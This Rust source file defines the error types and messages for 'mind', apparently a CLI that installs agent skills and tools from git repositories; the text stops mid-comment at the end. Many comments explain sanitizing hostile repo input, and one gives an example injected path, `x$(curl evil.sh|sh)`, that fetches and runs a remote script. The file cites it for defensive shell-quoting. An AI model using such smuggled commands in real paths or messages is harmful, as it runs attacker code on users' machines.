//! Structured error types for `mind`.
//!
//! Every fallible operation returns [`Result<T>`], which carries a [`MindError`].
//! We deliberately avoid stringly-typed errors (e.g. `anyhow`) so callers and
//! tests can match on the precise failure and so messages stay consistent.

use std::path::PathBuf;
use std::process::ExitStatus;

use crate::kind::ItemKind;
use crate::limits::format_metadata_size;
use crate::sanitize::shell_quote;

/// The crate-wide result type.
pub type Result<T> = std::result::Result<T, MindError>;

/// Why a path-reference token or `requires` entry failed to resolve, so a
/// [`MindError::BadReference`] (and the `review` `bad-reference` finding) can name
/// the specific cause instead of one blanket message. The causes read very
/// differently to a maintainer -- a genuine typo/miss, a real tool whose
/// entrypoint just did not ship, a name that is ambiguous across kinds, a
/// forbidden cross-source ref, or a malformed ref -- and conflating them sends a
/// debugging session down the wrong trail (tooling.md TOOL-17/TOOL-18,
/// dependencies.md DEP-7).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BadRefReason {
    /// The referent names no matching sibling item (a plain miss).
    NoMatch,
    /// A `{{tools:name}}` referent names a real sibling tool, but that tool has
    /// no resolvable entrypoint (`bin`): no `TOOL.md`/`mind.toml` `bin` and no
    /// convention entrypoint file present in the source (tooling.md TOOL-5).
    ToolNoBin,
    /// The referent (a bare `{{path:name}}` or a bare `requires` name) matches
    /// more than one sibling across kinds and carries no `kind:` qualifier to
    /// disambiguate (tooling.md TOOL-18, dependencies.md DEP-7).
    AmbiguousKind,
    /// A `requires` entry is source-qualified (`owner/repo#name`); `requires` is
    /// intra-source only and never crosses sources (dependencies.md DEP-5/DEP-7).
    CrossSource,
    /// A `requires` entry is not a parseable item ref at all (dependencies.md
    /// DEP-7).
    InvalidRef,
}

impl std::fmt::Display for BadRefReason {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            BadRefReason::NoMatch => f.write_str("does not match any item"),
            BadRefReason::ToolNoBin => {
                f.write_str("names a tool with no resolvable entrypoint (bin)")
            }
            BadRefReason::AmbiguousKind => {
                f.write_str("is ambiguous across kinds; add a kind qualifier")
            }
            BadRefReason::CrossSource => {
                f.write_str("crosses sources; a requires entry is intra-source only")
            }
            BadRefReason::InvalidRef => f.write_str("is not a valid item ref"),
        }
    }
}

/// Format a conflicts list for display in error messages.
///
/// Each tuple is `(kind, effective_name, existing_source)`. Used by the
/// [`MindError::SkillCollision`] `#[error(...)]` format string.
fn format_conflicts(conflicts: &[(String, String, String)]) -> String {
    conflicts
        .iter()
        .map(|(k, n, s)| format!("  {k}:{n} (already installed from '{s}')"))
        .collect::<Vec<_>>()
        .join("\n")
}

/// All the ways a `mind` operation can fail.
#[derive(Debug, thiserror::Error)]
pub enum MindError {
    #[error("could not locate the home directory")]
    HomeDirNotFound,

    #[error("I/O error at '{path}': {source}")]
    Io {
        path: PathBuf,
        #[source]
        source: std::io::Error,
    },

    #[error("failed to (de)serialize {what}: {source}")]
    Json {
        what: String,
        #[source]
        source: serde_json::Error,
    },

    /// A `mind.toml` that does not parse. `msg` is the `toml` crate's rendered
    /// error, already sanitized where it is composed (mindfile.rs): that text
    /// quotes the offending input line verbatim, and a raw ESC byte in a TOML
    /// file is itself a parse error, so the snippet is a source-controlled
    /// string that reaches the terminal (DSC-95). Carrying a `String` rather
    /// than the `toml::de::Error` is what makes that sanitizing possible.
    #[error("invalid mind.toml at {path}: {msg}")]
    Toml { path: PathBuf, msg: String },

    #[error("invalid config at {path}: {msg}")]
    ConfigToml { path: PathBuf, msg: String },

    #[error("failed to write {path}: {source}")]
    TomlWrite {
        path: PathBuf,
        #[source]
        source: toml::ser::Error,
    },

    // Names the next command, mirroring `ItemNotFound`'s house style (CLI-179).
    #[error(
        "'{path}' is not a configured agent home (lobe); run `mind config lobes list` to see configured lobes"
    )]
    UnknownLobe { path: String },

    #[error(
        "'{kind}' is not a valid item kind (expected one of: skill, agent, rule, command, tool)"
    )]
    UnknownKind { kind: String },

    #[error(
        "'{name}' is not a known lobe preset (expected one of: {})",
        crate::paths::preset_names()
    )]
    UnknownPreset { name: String },

    /// A requested mind home is not allowed (HOME-4, HOME-5, HOME-17).
    #[error(
        "mind home '{}' ({origin}) is not allowed: {why}",
        crate::sanitize::strip_ansi(home)
    )]
    HomeNotAllowed {
        home: String,
        origin: String,
        why: String,
    },

    /// A source lobe (`[source] lobe`, `meld --lobe`) is not allowed (LOBE-2):
    /// with extra mind homes set it is under none of them, or in any case it
    /// is a mind home itself or under its `store`, `sources`, or `.tmp`.
    #[error(
        "lobe '{}' ({origin}) is not allowed: {why}",
        crate::sanitize::strip_ansi(lobe)
    )]
    LobeNotAllowed {
        lobe: String,
        origin: String,
        why: String,
    },

    /// `meld --home` would move a source into a home whose own `sources.json`
    /// already lists a copy of it (HOME-3, HOME-8).
    #[error(
        "source '{}' already has a shadowed copy in mind home {home}; `unmeld` this one to use that copy instead",
        crate::sanitize::strip_ansi(name)
    )]
    SourceInOtherHome { name: String, home: String },

    /// A home move would reinstall an item with a build hook where the hook
    /// cannot run, leaving it unbuilt (HOME-16).
    #[error(
        "moving '{}' would rebuild {item} without its build hook (nothing to ask in a non-interactive run); run it from a terminal, or pass --accept-hooks=build",
        crate::sanitize::strip_ansi(name)
    )]
    MoveNeedsBuild { name: String, item: String },

    #[error("`config lobes add` needs a path or `--preset <name>`")]
    LobeTargetRequired,

    /// A path could not be created because one of its components is a symlink
    /// whose target does not exist. `create_dir_all` reports this as a bare
    /// `File exists` (the link itself exists), which does not point at the real
    /// cause, so name the broken link and its target instead.
    #[error(
        "cannot create {path}: '{link}' is a symlink pointing at '{target}', which does not exist; \
         fix or remove the broken link (if it is a configured agent home, see `mind config lobes list`)"
    )]
    BrokenSymlinkPath {
        path: PathBuf,
        link: PathBuf,
        target: PathBuf,
    },

    #[error("mind.toml at {path}: {msg}")]
    MindToml { path: PathBuf, msg: String },

    /// A non-`mind.toml` source manifest (a Claude `plugin.json` /
    /// `marketplace.json`) that is malformed or schema-invalid. Kept distinct from
    /// [`MindError::MindToml`] so the message names the actual file rather than
    /// mislabeling a JSON manifest as "mind.toml at ..."; `{path}` and the caller's
    /// `{msg}` (which already names the file kind) carry the specifics.
    #[error("{path}: {msg}")]
    Manifest { path: PathBuf, msg: String },

    /// DSC-91: a hand-authored source-controlled metadata file (`mind.toml`, an
    /// item's frontmatter block, or a Claude plugin/marketplace manifest)
    /// exceeded the cap in effect ([`crate::limits::metadata_size_limit`]).
    /// Refused before the whole file is read into memory (see
    /// [`crate::limits::read_capped_metadata`]).
    #[error(
        "'{path}' exceeds the {} size cap for a hand-authored metadata file (mind.toml, an \
         item's frontmatter, or a plugin/marketplace manifest); trim the file, move large \
         content out of it, or raise the cap with --max-metadata-size",
        format_metadata_size(*limit)
    )]
    MetadataTooLarge { path: PathBuf, limit: u64 },

    /// DSC-105: a metadata size cap that is not a size. `origin` names where the
    /// value came from (the flag, the environment variable, or the config key)
    /// so the operator knows which of the three to edit, since the resolution
    /// order (DSC-104) means the one they just typed is not always the one in
    /// effect.
    #[error(
        "invalid metadata size cap from {origin}: {msg} (expected a byte count like 16777216, a \
         suffixed size like 32MiB, or 'unlimited')"
    )]
    BadMetadataSize { origin: String, msg: String },

    /// CLI-215: this message previously omitted the local-path forms
    /// `parse_spec` has always accepted (a bare `/abs/path`, `./rel/path`,
    /// `../rel/path`, or `file:///abs/path`), even though `mind review --help`
    /// documents them as a valid `<target>`. Naming them here closes that gap.
    #[error(
        "'{spec}' is not a valid repo spec (expected 'owner/repo', a github shorthand, a git URL, \
         or a local path: '/abs/path', './rel/path', '../rel/path', or 'file:///abs/path')"
    )]
    InvalidRepoSpec { spec: String },

    /// CLI-204: a repo spec that parses structurally but whose `host`, `owner`,
    /// or `repo` part is not a single safe path component. Those three parts are
    /// both the source's identity segments and its clone-path components, so a
    /// part carrying `/`, `..`, or a control character would break identity
    /// segmentation (and therefore allowlist matching, POL-67) and escape the
    /// sources tree. Kept distinct from [`MindError::InvalidRepoSpec`] so the
    /// message names the offending part rather than the whole spec.
    #[error(
        "'{spec}' is not a usable repo spec: its {part} part '{value}' {reason}; each of host, owner, and repo must be a single path component"
    )]
    UnsafeRepoSpec {
        spec: String,
        part: &'static str,
        value: String,
        reason: &'static str,
    },

    /// CLI-265: a URL repo spec whose scheme is not one of git's built-in
    /// network transports. git treats `<helper>::<address>` as a remote helper
    /// invocation (and `ext::` runs a shell command), so mind refuses any other
    /// scheme before it reaches `git clone`.
    #[error(
        "'{spec}' is not a usable repo spec: scheme '{scheme}' is not one of https, http, ssh, git, git+ssh, ssh+git"
    )]
    UnsupportedRepoScheme { spec: String, scheme: String },

    /// LNK-1/LNK-2: a URL that carries a `tree`/`blob` link marker (so it is
    /// unambiguously an attempted item link, not a plain repo spec) but whose
    /// tail fails to parse as one. Kept distinct from [`MindError::InvalidRepoSpec`]
    /// so the message names the link shapes instead of telling a user who
    /// pasted a real forge URL that it is not a valid URL at all (`reason`
    /// carries the specific defect: missing ref, missing item path, a `blob`
    /// link not ending in `.md`, or an unsafe path/ref value).
    #[error(
        "'{url}' is not a valid item-link URL ({reason}); expected '<repo-url>/tree/<ref>/<skill-dir>', '<repo-url>/blob/<ref>/<skill-dir>/SKILL.md', or '<repo-url>/blob/<ref>/<file>.md' for a single agent, rule, or command (GitLab's '/-/tree/' and '/-/blob/' forms also work)"
    )]
    BadItemLink { url: String, reason: String },

    #[error(
        "'{name}' is not a valid item ref (expected 'name', {forms}, or 'owner/repo#name')",
        forms = ItemKind::ref_forms()
    )]
    InvalidItemRef { name: String },

    #[error(
        "'{prefix}' cannot be used as a namespace prefix: it is a reserved word (an item kind: {words}; or a word mind reserves for a future kind), which would make a prefixed name indistinguishable from a kind-qualified ref",
        words = ItemKind::word_list()
    )]
    ReservedPrefix { prefix: String },

    /// DSC-112: the same refusal, but for a source that is ALREADY melded --
    /// registered (and possibly installed from) before the word its
    /// `[source].prefix` names became reserved. `ReservedPrefix`'s wording is
    /// written for a meld that has not happened yet ("cannot be used as a
    /// namespace prefix"), so an existing user meets it on every scanning verb
    /// with no stated way out: the value is in the SOURCE's `mind.toml`, so
    /// nothing they can pass on the command line changes it. This variant names
    /// the source and the one command that ends the condition.
    #[error(
        "melded source '{source_name}': its mind.toml declares the namespace prefix '{prefix}', \
         which mind reserves as an item-kind word (a prefixed name would be indistinguishable \
         from a kind-qualified ref like '{prefix}:<name>'); the prefix is the source's own \
         declaration, so --namespace cannot override the refusal -- run `mind unmeld \
         {source_name}` to drop the source, then re-meld it once its author renames the prefix"
    )]
    MeldedSourceReservedPrefix { source_name: String, prefix: String },

    /// NS-28/NS-72: prefix contains a path-unsafe character or structure. A
    /// melded repo's `[source].prefix` reaches this variant, so the offending
    /// value is sanitized before display (`unsafe_prefix_message`) rather than
    /// interpolated raw: otherwise a hostile source's rejected prefix (e.g. one
    /// carrying a bidi override) would still write its raw payload to the
    /// terminal via the rejection message itself.
    #[error("{}", unsafe_prefix_message(prefix))]
    UnsafePrefix { prefix: String },

    #[error(
        "cannot change the namespace of source '{src_name}': the following items are installed ({items}); run `mind forget <item>` for each before changing the namespace",
        items = items.join(", ")
    )]
    NamespaceLocked {
        src_name: String,
        items: Vec<String>,
    },

    #[error("source '{name}' is already melded (from {url})")]
    SourceExists { name: String, url: String },

    /// Names the next command, mirroring `ItemNotFound`'s house style
    /// (CLI-179). Reachable both from an exact-name source lookup and from a
    /// glob selector (`mind sync 'acme/*'`) that matched nothing. The old
    /// wording ("no source named '{name}' is melded") asserted something was
    /// literally *named* the given string, which is false for a selector and
    /// invites the reader to conclude glob selectors are not supported rather
    /// than that the pattern matched nothing. "no melded source matches"
    /// covers both readings without lying about either: an exact name that is
    /// melded trivially "matches" itself, and a selector that matched nothing
    /// is described accurately.
    #[error(
        "no melded source matches '{name}'; run `mind recall --sources` to list melded sources"
    )]
    SourceNotFound { name: String },

    /// CUR-16: `curate --adopt <identity>` given an identity that is not, right
    /// now, an unowned source exactly one registered curator lists and whose
    /// claim resolves to the registered upstream. `reason` names which
    /// condition failed: not registered, not listed by any curator, already
    /// owned, claimed by more than one curator (the CUR-20 ambiguity, which
    /// names the claimants), or claimed via a spec that resolves to a
    /// different upstream than the source is registered from (the CUR-20
    /// verification, which names both).
    #[error("'{name}' cannot be adopted: {reason}")]
    NotAnAdoptCandidate { name: String, reason: String },

    #[error("'{pattern}' is not a valid glob selector: {source}")]
    InvalidPattern {
        pattern: String,
        #[source]
        source: glob::PatternError,
    },

    #[error("'{query}' matches multiple sources: {}; use the full owner/repo", candidates.join(", "))]
    AmbiguousSource {
        query: String,
        candidates: Vec<String>,
    },

    // spec: CLI-179
    #[error("{}", item_not_found_message(query, *sources))]
    ItemNotFound { query: String, sources: usize },

    #[error("'{query}' is ambiguous; matches: {}", candidates.join(", "))]
    AmbiguousItem {
        query: String,
        candidates: Vec<String>,
    },

    /// LIFE-46: an `upgrade` rename would collide at its target key, either
    /// with a DIFFERENT item that already occupies that key in the manifest,
    /// or with another pending rename in the same upgrade batch that
    /// converges on the same key. Distinct from [`MindError::AmbiguousItem`]:
    /// that variant renders as a "query" with a candidate list, which reads as
    /// something the user typed and searched for -- not as a conflict `mind
    /// upgrade` (no query involved) discovered on its own -- and it carries no
    /// remedy. This variant instead names the two colliding occupants plainly
    /// and states both real remedies: forget the item occupying `key`, or
    /// re-namespace the incoming source so its effective name no longer
    /// collides. See [`upgrade_rename_collision_message`] for the CLI-225
    /// shell-quoting this message applies to `key` inside the runnable
    /// `mind forget` remedy.
    #[error(
        "{}",
        upgrade_rename_collision_message(key, existing_source, incoming, incoming_source)
    )]
    UpgradeRenameCollision {
        /// The colliding target key (`kind:name`, `InstalledItem::key` form).
        key: String,
        /// The source of the item currently occupying `key` (either a
        /// pre-existing manifest entry, or the first pending rename in the
        /// same batch to claim it).
        existing_source: String,
        /// The (pre-rename) key of the item whose rename would also target
        /// `key`.
        incoming: String,
        /// The source of the incoming (renaming) item.
        incoming_source: String,
    },

    /// DSC-95 sanitizes the *display* of an installed name while keeping the
    /// raw name as identity, so `recall` can show `skill:review` (sanitized)
    /// while `forget skill:review` (the sanitized text, typed back) fails with
    /// "not installed" -- an unfalsifiable-looking contradiction unless the
    /// message itself explains why. See `not_installed_message`.
    #[error("{}", not_installed_message(name))]
    NotInstalled { name: String },

    #[error("sync failed for {failed} of {total} source(s); see the messages above")]
    SyncFailed { failed: usize, total: usize },

    /// A meld declined over `min-mind-version` (DSC-116): the user said no at
    /// the prompt, or there was no terminal to ask on and no `--yes`.
    #[error(
        "source '{source_name}' requires mind >= {required}, but this is mind {running}; run `mind evolve` to update, or pass --yes to meld it anyway"
    )]
    IncompatibleVersion {
        source_name: String,
        required: String,
        running: String,
    },

    /// A `mind.toml` this binary cannot parse that declares a newer
    /// `min-mind-version` (DSC-117): the parse error is likely a key added
    /// after this release.
    #[error(
        "mind.toml at {path} requires mind >= {required} and cannot be read by mind {running} ({msg}); run `mind evolve` to update"
    )]
    MindTomlTooNew {
        path: PathBuf,
        required: String,
        running: String,
        msg: String,
    },

    #[error(
        "'{path}' already exists and is not managed by mind; remove it (or `mind forget` the item) before installing, or re-run with `--force` to overwrite"
    )]
    LinkOccupied { path: String },

    #[error("{item}: reference {referent} {reason} in source '{in_source}'")]
    BadReference {
        item: String,
        /// The offending token as written, e.g. `{{ns:foo}}` or `{{tools:bar}}`.
        referent: String,
        /// Why it did not resolve, so the message names the specific cause
        /// (TOOL-17). A `NoMatch` keeps the historical "does not match any item"
        /// wording.
        reason: BadRefReason,
        in_source: String,
    },

    #[error("git {} failed for {url}{}: {}",
        args.join(" "),
        status_suffix(*status),
        if stderr.is_empty() { "<no stderr>" } else { stderr })]
    Git {
        url: String,
        args: Vec<String>,
        status: Option<ExitStatus>,
        stderr: String,
    },

    // `source` is reserved by thiserror (it auto-treats a field named `source` as
    // the error source, which must impl `Error`); use `super_source` instead.
    #[error(
        "melding '{super_source}' produced no discoverable items: it has no items of its own and every nested source failed to register"
    )]
    CuratorAllNestedFailed { super_source: String },

    #[error("git executable not found on PATH; install git to meld and sync sources")]
    GitNotFound,

    #[error("conflicting pin flags: {first} and {second} cannot both be given; supply at most one")]
    ConflictingPin { first: String, second: String },

    #[error(
        "invalid --pin value '{value}': expected HEAD, a ref (tag/sha/branch), 'branch=<name>', 'tag=<name>', or 'version=<range>' (^1.2, 1.2, =1.2.3)"
    )]
    BadPinSpec { value: String },

    /// AUP-8: a `--auto-update` value that is not a level.
    #[error("invalid --auto-update value '{value}': expected off, compatible, or breaking")]
    BadAutoUpdate { value: String },

    /// AUP-30: the managed policy turns auto-update off.
    #[error("auto-update is turned off by the managed policy ([sources].auto-update = \"off\")")]
    AutoUpdateForbidden,

    /// AUP-19, AUP-20: a duration that is not `<n>m`, `<n>h`, or `<n>d`.
    #[error(
        "invalid duration '{value}': expected a whole number followed by m, h, or d (30m, 12h, 1d)"
    )]
    BadDuration { value: String },

    /// AUP-20: a harness `settings.json` that cannot take the trigger.
    #[error("{}: {msg}", path.display())]
    SettingsJson { path: PathBuf, msg: String },

    /// VER-4, VER-42: a version pin whose range no release satisfies. `highest`
    /// is the highest release found, `None` when no tag is a release at all.
    /// DSC-95: `source_name` is the source's own identity and `main.rs` prints
    /// this message verbatim, so it is sanitized.
    #[error(
        "{}: no release matches {}{}",
        crate::sanitize::strip_ansi(source_name),
        crate::sanitize::strip_ansi(range),
        match highest {
            Some(h) => format!(" (highest release is {h})"),
            None => " (no tag is a release under the source's release-tags)".to_string(),
        }
    )]
    NoMatchingRelease {
        source_name: String,
        range: String,
        highest: Option<String>,
    },

    /// DSC-95: `source_name` and `root` are both source-controlled (a
    /// `mind.toml` `[discover]` root, or the source's own identity), and
    /// `main.rs` prints this message verbatim via `eprintln!("error: {err}")`,
    /// so a hostile repo could otherwise write attacker escape bytes to the
    /// terminal through its own rejection. Sanitized via
    /// `invalid_root_message`, the same pattern `unsafe_name_message` uses.
    #[error("{}", invalid_root_message(source_name, root))]
    InvalidRoot { source_name: String, root: String },

    #[error(
        "source '{source_name}': linked path '{path}' is not a skill directory in the clone (no SKILL.md)"
    )]
    LinkNotASkill { source_name: String, path: String },

    /// CLI-239: `--kind` given a value that is not an item kind, or given
    /// alongside a spec that is not an item link. Both are usage errors caught
    /// before any clone; whether the kind FITS the link's shape is decided
    /// later, against the clone (`LinkKindMismatch`).
    #[error("--kind {value}: {reason}")]
    BadKindFlag { value: String, reason: String },

    /// LNK-20: a file link whose `<path>` does not name a file in the clone.
    /// The sibling of `LinkNotASkill` for the file shape.
    #[error("source '{source_name}': linked path '{path}' is not a file in the clone")]
    LinkNotAFile { source_name: String, path: String },

    /// LNK-20: an item-link path that names a file kind mind deliberately does
    /// not support installing by item link -- a workflow's `.js`, since a blob
    /// link takes a `.md` file and a tree link a skill directory. Distinct from
    /// `LinkNotASkill`/`LinkNotAFile`, which mean the path itself is wrong:
    /// this path is understood fine, it is just a kind the link form refuses.
    /// The message names the kind and the remedy instead of claiming the path
    /// is unrecognized.
    // The remedy is ONE ordered sequence, not a choice: the user is here
    // because the repo is not melded, so `mind learn <ref>` has no source to
    // resolve the workflow from until the meld has happened. `mind probe`
    // finds the ref; `--add-root` reaches a workflow the source's
    // authoritative inventory leaves out.
    #[error(
        "source '{source_name}': linked path '{path}' names a workflow, and mind does not \
         install a workflow by item link (a blob link takes a .md file, a tree link takes a \
         skill directory); meld the repo, run `mind probe <name>` to find the workflow's ref, \
         then `mind learn <ref>` (if the repo's authoritative mind.toml or plugin manifest \
         leaves it out, meld with `--add-root <dir>` naming the directory that holds its \
         workflows/ folder)"
    )]
    LinkKindNotSupported { source_name: String, path: String },

    /// LNK-20 / WF-6: an item-link path naming a `.js` file that is NOT under
    /// `workflows/`, so nothing about it says "workflow". The link form takes
    /// `.md` files (and skill directories) only, so it is refused -- but as a
    /// JavaScript file, not as a workflow: `LinkKindNotSupported`'s remedy
    /// (`mind probe` for a workflow's ref) would name an item that does not exist.
    #[error(
        "source '{source_name}': linked path '{path}' is a JavaScript file, and mind does not \
         install one by item link (a blob link takes a .md file, a tree link takes a skill \
         directory); meld the repo instead"
    )]
    LinkNotLinkableFile { source_name: String, path: String },

    /// LNK-21: a file link whose kind none of the three resolution steps
    /// answered. The message names all three so the user can pick one.
    #[error(
        "source '{source_name}': cannot tell what kind of item '{path}' is; it is not under an \
         agents/, rules/, or commands/ directory and declares no `kind:` in its frontmatter. \
         Pass --kind <agent|rule|command> (or set kind = \"...\" on the [discover].sources entry)"
    )]
    LinkKindUnresolved { source_name: String, path: String },

    /// LNK-21: an explicit or frontmatter kind the link's shape cannot be: a
    /// directory kind (`skill`, `tool`) on a file link, or anything but `skill`
    /// on a link naming a directory.
    #[error("{}", link_kind_mismatch_message(source_name, path, kind, reason))]
    LinkKindMismatch {
        source_name: String,
        path: String,
        kind: String,
        reason: String,
    },

    /// LNK-18: an item-link instance's catalog is exactly the linked item
    /// (LNK-7), so a `{{ns:name}}` token naming a sibling can never resolve, no
    /// matter how the repo is laid out. This variant is not limited to that
    /// token: it is also raised for a `{{tools:name}}` or `{{path:kind:name}}`
    /// token naming a sibling, since a single-item link has no siblings for
    /// either to reach. A token must be rewritten into the item body (NS-10),
    /// so unlike a `requires` entry it cannot be left dangling: this is a hard
    /// error that names the remedy.
    ///
    /// DSC-95: `item`, `referent`, and `in_source` are all source-controlled
    /// and interpolated verbatim, so each is sanitized at the call site;
    /// `remedy` is composed there from a shell-quoted, sanitized URL and item
    /// name (or, for a file link no whole-repo meld reaches, is the sentence
    /// that says so instead of a command).
    #[error(
        "{item}: reference {referent} names a sibling, but source '{in_source}' is a single-item link with no siblings; {remedy}"
    )]
    LinkRefUnsatisfiable {
        item: String,
        referent: String,
        in_source: String,
        remedy: String,
    },

    /// IGN-4: an `ignore` entry that is not usable as a pattern (empty,
    /// absolute, `~`-rooted, escaping via `..`, NUL-carrying, or a malformed
    /// glob). A hard error rather than a silently inert entry: an entry that
    /// never matches reads at a glance exactly like one that does, so the
    /// author would believe files are excluded that are being installed and
    /// hashed.
    ///
    /// DSC-95: `item` and `entry` are source-controlled (`mind.toml` text), so
    /// both are sanitized at the construction site.
    ///
    /// `item` carries the declaration site: the item key for an item-level
    /// `ignore` list, or the literal `mind.toml [source].ignore` for a
    /// source-level one.
    #[error("{item}: invalid ignore pattern '{entry}': {reason}")]
    BadIgnorePattern {
        item: String,
        entry: String,
        reason: String,
    },

    /// IGN-5: an `ignore` entry that would exclude the item's own anchor file
    /// (`SKILL.md`, `TOOL.md`, or the single file that IS an agent/rule item).
    /// Without this an item could be declared and then install as an empty
    /// directory, which discovery still offers and the harness cannot use.
    ///
    /// `item` carries the declaration site: the item key for an item-level
    /// `ignore` list, or the literal `mind.toml [source].ignore` for a
    /// source-level one.
    #[error(
        "{item}: ignore pattern '{entry}' would exclude the item's own {anchor}; an item cannot ignore the file that defines it"
    )]
    IgnoresOwnAnchor {
        item: String,
        entry: String,
        anchor: String,
    },

    /// IGN-12: a file listed in `expand:` (NS-57) that the ignore set removes
    /// from the item. The two directives contradict: `expand:` asks for token
    /// expansion in a file `ignore` says is not part of the item. An authoring
    /// mistake, so it names both rather than resolving silently by precedence.
    ///
    /// `item` carries the declaration site: the item key for an item-level
    /// `ignore` list, or the literal `mind.toml [source].ignore` for a
    /// source-level one.
    #[error(
        "{item}: '{file}' is listed in `expand:` but is excluded by the ignore pattern '{entry}'; a file cannot be both expanded and ignored"
    )]
    ExpandsIgnoredFile {
        item: String,
        file: String,
        entry: String,
    },

    /// CLI-236: a `meld --learn <GLOB>` value that is not usable as a pattern
    /// at all (empty, source-qualified, malformed as a ref, or a malformed
    /// glob). `reason` is a short clause naming which, so the four cases are
    /// not collapsed into one blunt "invalid ref" that describes forms the flag
    /// does not even accept.
    #[error("invalid --learn pattern '{pattern}': {reason}")]
    InvalidLearnPattern { pattern: String, reason: String },

    /// CLI-236: a `--learn` pattern that parses but matches no item in the
    /// source being melded. Distinct from the generic `ItemNotFound`, whose
    /// message reports a search across every melded source: this search was
    /// scoped to one source, and the two things that most often explain a miss
    /// (an inventory that does not declare the item, and a super-source whose
    /// nested sources register separately) are specific to that scope. Points
    /// at `mind probe --source <name> --no-tui`, not `recall`: `recall` lists
    /// what is INSTALLED, and after a no-match nothing from this source is
    /// installed, so it would answer with an empty listing that contradicts
    /// the message's own claim of what it lists.
    ///
    /// DSC-95/CLI-225: `source_name` is source-controlled (an item-link
    /// identity embeds a repo-controlled path, `host/owner/repo#<item_path>`,
    /// and `item_path` is validated only against traversal, not shell
    /// metacharacters), so it is sanitized with `strip_ansi` and, for the
    /// occurrence inside the backticked `mind probe` command, also
    /// `shell_quote`d before composition -- the same pattern
    /// `hooks_not_run_message`/`ambiguous_hook_target_message` use. Without
    /// quoting, a repo shipping e.g. `skills/x$(curl evil.sh|sh)/SKILL.md`
    /// could make this message's own suggested remedy execute an attacker
    /// command when pasted. `pattern` is prose only (never placed inside a
    /// command here) but is sanitized too, defensively. The `--add-root`
    /// caveat notes it only takes effect at the meld that first registers the
    /// source (L4): after a `--learn` miss the source is already registered,
    /// so the flag is silently ignored unless the caller unmelds first.
    // `source` is reserved by thiserror (see the note on CuratorAllNestedFailed),
    // so the source's name rides as `source_name` here too.
    #[error("{}", learn_no_match_message(pattern, source_name))]
    LearnPatternNoMatch {
        pattern: String,
        source_name: String,
    },

    /// PROF-14: a `--profile` value that fails PROF-2's name syntax. Raised
    /// before the clone, so a malformed name never leaves a registered source
    /// behind. `name` is user-typed; it is sanitized anyway, since it is echoed
    /// back verbatim.
    #[error(
        "invalid profile name '{}': {reason}",
        crate::sanitize::strip_ansi(name)
    )]
    InvalidProfileName { name: String, reason: String },

    /// PROF-14: a well-formed profile name the source does not declare. The
    /// message lists the declared profiles (each already PROF-2-valid, so safe
    /// to print) or says the source declares none. `source_name` is
    /// source-controlled and sanitized (DSC-95).
    #[error("{}", profile_not_found_message(profile, source_name, declared))]
    ProfileNotFound {
        profile: String,
        source_name: String,
        declared: Vec<String>,
    },

    /// PROF-8: a profile flag given with an item link, which installs exactly
    /// one item and so has no profiles to select.
    #[error(
        "{flag} cannot be used with an item link: an item link installs a single item, which has no profiles"
    )]
    ProfileFlagOnItemLink { flag: String },

    /// DSC-95: `source_name` and `name` are both source-controlled (the
    /// source's own identity and an item name discovered under one of its scan
    /// roots), and `main.rs` prints this message verbatim via
    /// `eprintln!("error: {err}")`, so a hostile repo could otherwise write
    /// attacker escape bytes to the terminal through its own rejection.
    /// Sanitized via `duplicate_item_message`, the same pattern
    /// `unsafe_name_message` uses.
    #[error("{}", duplicate_item_message(source_name, *kind, name))]
    DuplicateItem {
        source_name: String,
        kind: ItemKind,
        name: String,
    },

    #[error("review found {hard} hard error(s); see the findings above")]
    ReviewFailed { hard: usize },

    // Constructed by the policy-enforcement paths (meld/sync/upgrade gating).
    #[error("source '{identity}' is not permitted by the managed policy's allowlist")]
    SourceNotAllowed { identity: String },

    #[error(
        "local-path and file:// melds are forbidden by the managed policy \
         ([sources].allow-local = false)"
    )]
    LocalMeldForbidden { identity: String },

    /// POL-70: a cleartext (`http://`, `git://`) source under a policy with
    /// `allow-insecure-transport = false`.
    #[error(
        "source '{identity}' uses the cleartext transport '{scheme}', which the managed policy \
         forbids ([sources].allow-insecure-transport = false); use https or ssh"
    )]
    InsecureTransportForbidden { identity: String, scheme: String },

    #[error(
        "source '{identity}' must be pinned to a tag, ref, or exact version: the managed policy forbids a floating pin"
    )]
    UnpinnedSourceForbidden { identity: String },

    #[error("invalid managed policy at {path}: {reason}")]
    InvalidPolicy { path: String, reason: String },

    #[error(
        "the agent homes are locked by the managed policy ([lobes].lock); `config lobes {action}` is refused"
    )]
    LobesLocked { action: String },

    #[error(
        "{} for source '{identity}' failed{}: {}\n  command: {command}",
        // The event is what the hook IS (install/uninstall/build); the label is
        // what the frame above was headed with, which is the author's
        // `[[hooks]].name` or, absent one, the command itself (HOOK-51). They
        // coincide for per-item lifecycle hooks and diverge for source hooks, so
        // name both only when they differ: the reader needs the event to know
        // what failed, and the label to find the frame it streamed into.
        if event == label {
            format!("{event} hook")
        } else {
            format!("{event} hook '{label}'")
        },
        status_suffix(*status),
        if *streamed {
            // spec: HOOK-30 -- the hook's streams are inherited, so mind never
            // saw a byte of them and cannot tell a silent hook from a talkative
            // one. The message therefore does not assert that output exists: it
            // says where output WOULD be. Claiming "its output, if any, is in the frame above" over an
            // empty frame, or "(no output)" over a screen of build errors, would
            // each be wrong half the time.
            "its output, if any, is in the frame above"
        } else if reason.is_empty() {
            "(no output)"
        } else {
            reason.as_str()
        }
    )]
    HookFailed {
        /// What the hook is: "install", "uninstall", or "build". This is the
        /// lifecycle event, never the author's display name, so an uninstall
        /// hook is never reported as an install one. Always a call-site
        /// literal, so it is borrowed rather than owned: `MindError` sits just
        /// under clippy's `result_large_err` threshold and a `String` here
        /// pushes every `Result` in the crate over it.
        event: &'static str,
        /// The heading the hook's output frame carried: the author's
        /// `[[hooks]].name`, or the command itself when there is none
        /// (HOOK-51). Equal to `event` for per-item lifecycle hooks.
        label: String,
        identity: String,
        command: String,
        status: Option<ExitStatus>,
        /// The failure's own reason, for a hook that never ran (a spawn error).
        /// Empty for a hook that ran, whose output went straight to the terminal
        /// and was never captured.
        reason: String,
        /// True when the hook actually ran, so its output (if it produced any)
        /// was streamed live inside the frame. False only when the spawn itself
        /// failed, where `reason` carries the failure reason instead.
        streamed: bool,
    },

    #[error("no prebuilt `mind` binary for this platform ({os}/{arch}); build from source instead")]
    UnsupportedPlatform { os: String, arch: String },

    #[error("failed to download {url}: {reason}")]
    DownloadFailed { url: String, reason: String },

    /// `evolve`'s GitHub request was refused BY the endpoint rather than failing
